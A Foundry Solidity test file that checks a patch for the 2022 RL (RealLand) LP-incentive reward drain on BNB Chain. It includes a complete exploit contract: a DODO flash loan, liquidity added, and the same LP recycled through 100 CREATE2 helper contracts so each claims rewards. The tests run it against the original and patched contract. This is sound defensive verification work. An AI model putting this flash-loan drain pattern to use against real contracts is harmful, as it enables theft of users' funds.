// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the RL (RealLand) LP-incentive drain (Oct 2022).
//
// The fix (patch/fix.diff): RLLpIncentive pays rewards only on LP escrowed in the
// contract (stake/withdraw), sized by userStaked[user] and shared over totalStaked,
// instead of on the live wallet balance lpToken.balanceOf(user) shared over the LP
// token's totalSupply. New state is appended, so the deployed storage layout is kept.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-RL_exp --match-path test/RL_patch.sol -vv

interface IDODOPatch {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IRLLpIncentivePatched {
    function distributeAirdrop(address user) external;
    function stake(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function userStaked(address user) external view returns (uint256);
    function totalStaked() external view returns (uint256);
}

address constant RL_ADDR = 0x4bBfae575Dd47BCFD5770AB4bC54Eb83DB088888;
address constant RLL_ADDR = 0x335ddcE3f07b0bdaFc03F56c1b30D3b269366666;
address constant PAIR_ADDR = 0xD9578d4009D9CC284B32D19fE58FfE5113c04A5e;
address constant USDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;
address constant DODO_ADDR = 0xD7B7218D778338Ea05f5Ecce82f86D365E25dBCE;
address constant ROUTER_ADDR = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

/// Copied from test/RL_exp.sol: one disposable claimant.
contract AirDropRewardContractP {
    IERC20 RL = IERC20(RL_ADDR);
    IRLLpIncentivePatched RLL = IRLLpIncentivePatched(RLL_ADDR);
    IERC20 Pair = IERC20(PAIR_ADDR);

    constructor() {
        RL.transfer(address(this), 0);
    }

    function airDropReward(address receiver) external {
        RLL.distributeAirdrop(address(this));
        RL.transfer(receiver, RL.balanceOf(address(this)));
        Pair.transfer(receiver, Pair.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/RL_exp.sol (it runs inline on the test contract
/// there), moved into its own contract so it can run against both versions.
contract RLAttacker {
    IERC20 USDT = IERC20(USDT_ADDR);
    IERC20 RL = IERC20(RL_ADDR);
    IDODOPatch dodo = IDODOPatch(DODO_ADDR);
    IERC20 Pair = IERC20(PAIR_ADDR);
    Uni_Router_V2 Router = Uni_Router_V2(ROUTER_ADDR);
    address[] public contractAddress;

    function airDropContractFactory() external {
        address _add;
        bytes memory bytecode = type(AirDropRewardContractP).creationCode;
        for (uint256 _salt = 0; _salt < 100; _salt++) {
            assembly {
                _add := create2(0, add(bytecode, 32), mload(bytecode), _salt)
            }
            contractAddress.push(_add);
        }
    }

    function run() external {
        USDT.approve(address(Router), ~uint256(0));
        RL.approve(address(Router), ~uint256(0));
        Pair.approve(address(Router), ~uint256(0));
        dodo.flashLoan(0, 450_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        buyRLAndAddLiquidity();
        for (uint256 i = 0; i < contractAddress.length; i++) {
            Pair.transfer(contractAddress[i], Pair.balanceOf(address(this)));
            (bool success,) = contractAddress[i].call(abi.encodeWithSignature("airDropReward(address)", address(this)));
            require(success);
        }
        removeLiquidityAndSellRL();
        USDT.transfer(msg.sender, 450_000 * 1e18);
    }

    function buyRLAndAddLiquidity() internal {
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(RL);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            150_000 * 1e18, 0, path, address(this), block.timestamp
        );
        Router.addLiquidity(
            address(USDT),
            address(RL),
            USDT.balanceOf(address(this)),
            RL.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
    }

    function removeLiquidityAndSellRL() internal {
        Router.removeLiquidity(
            address(USDT), address(RL), Pair.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        address[] memory path = new address[](2);
        path[0] = address(RL);
        path[1] = address(USDT);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            RL.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract RLPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x335ddce3f07b0bdafc03f56c1b30d3b269366666.hex";

    IERC20 USDT = IERC20(USDT_ADDR);
    IERC20 RL = IERC20(RL_ADDR);
    IERC20 Pair = IERC20(PAIR_ADDR);
    IRLLpIncentivePatched RLL = IRLLpIncentivePatched(RLL_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_794_289);
        vm.label(RLL_ADDR, "RLLpIncentive");
    }

    function _applyPatch() internal {
        vm.etch(RLL_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same order as test/RL_exp.sol: helpers registered, one day passes, then the flash loan.
    function _prepareAttack() internal returns (RLAttacker attacker) {
        attacker = new RLAttacker{salt: bytes32(uint256(0x52))}();
        attacker.airDropContractFactory();
        vm.warp(block.timestamp + 24 * 60 * 60);
    }

    /// Control: the unpatched contract pays every helper for the same LP.
    function test_vulnerable_lpReusedToDrainRewards() public {
        uint256 rlBefore = RL.balanceOf(RLL_ADDR);
        RLAttacker attacker = _prepareAttack();
        attacker.run();
        uint256 drained = rlBefore - RL.balanceOf(RLL_ADDR);
        emit log_named_decimal_uint("vulnerable: RL drained from RLLpIncentive", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", USDT.balanceOf(address(attacker)), 18);
        assertGt(drained, 900_000e18, "the same LP is paid ~100 times");
        assertGt(USDT.balanceOf(address(attacker)), 9_000e18, "attacker profits");
    }

    /// The patched contract: the same attack earns no RL and cannot repay the flash loan.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 rlBefore = RL.balanceOf(RLL_ADDR);
        RLAttacker attacker = _prepareAttack();

        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: RLLpIncentive RL before", rlBefore, 18);
        emit log_named_decimal_uint("patched: RLLpIncentive RL after", RL.balanceOf(RLL_ADDR), 18);
        assertEq(RL.balanceOf(RLL_ADDR), rlBefore, "no reward RL leaves the incentive contract");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Without the flash loan's repayment masking it: a helper holding LP in its wallet
    /// (not staked) is paid nothing, however long ago it registered.
    function test_patched_walletLpEarnsNothing() public {
        _applyPatch();
        address holder = makeAddr("walletHolder");
        deal(PAIR_ADDR, holder, 1_000e18);
        RLL.distributeAirdrop(holder); // register
        vm.warp(block.timestamp + 1 days);
        uint256 rlBefore = RL.balanceOf(RLL_ADDR);
        RLL.distributeAirdrop(holder);
        assertEq(RL.balanceOf(RLL_ADDR), rlBefore, "unstaked LP earns no RL");
        assertEq(RL.balanceOf(holder), 0);
    }

    /// The patch keeps liquidity mining working: stakers earn the daily emission pro rata
    /// and can withdraw their LP.
    function test_patched_stakersEarnProRataAndWithdraw() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(PAIR_ADDR, alice, 300e18);
        deal(PAIR_ADDR, bob, 100e18);

        vm.startPrank(alice);
        Pair.approve(RLL_ADDR, type(uint256).max);
        RLL.stake(300e18);
        vm.stopPrank();
        vm.startPrank(bob);
        Pair.approve(RLL_ADDR, type(uint256).max);
        RLL.stake(100e18);
        vm.stopPrank();
        assertEq(RLL.totalStaked(), 400e18);
        assertEq(Pair.balanceOf(RLL_ADDR), 400e18, "LP is escrowed");

        vm.warp(block.timestamp + 1 days);
        uint256 rlBefore = RL.balanceOf(RLL_ADDR);
        RLL.distributeAirdrop(alice);
        uint256 alicePaid = rlBefore - RL.balanceOf(RLL_ADDR);
        RLL.distributeAirdrop(bob);
        uint256 bobPaid = rlBefore - alicePaid - RL.balanceOf(RLL_ADDR);
        emit log_named_decimal_uint("patched: alice (300 LP) paid", alicePaid, 18);
        emit log_named_decimal_uint("patched: bob (100 LP) paid", bobPaid, 18);
        // 5,000 RL per day shared 3:1.
        assertApproxEqRel(alicePaid, 3_750e18, 1e15);
        assertApproxEqRel(bobPaid, 1_250e18, 1e15);
        assertGt(RL.balanceOf(alice), 0);

        vm.prank(alice);
        RLL.withdraw(300e18);
        assertEq(Pair.balanceOf(alice), 300e18, "LP returned");
        assertEq(RLL.userStaked(alice), 0);
        assertEq(RLL.totalStaked(), 100e18);
    }
}
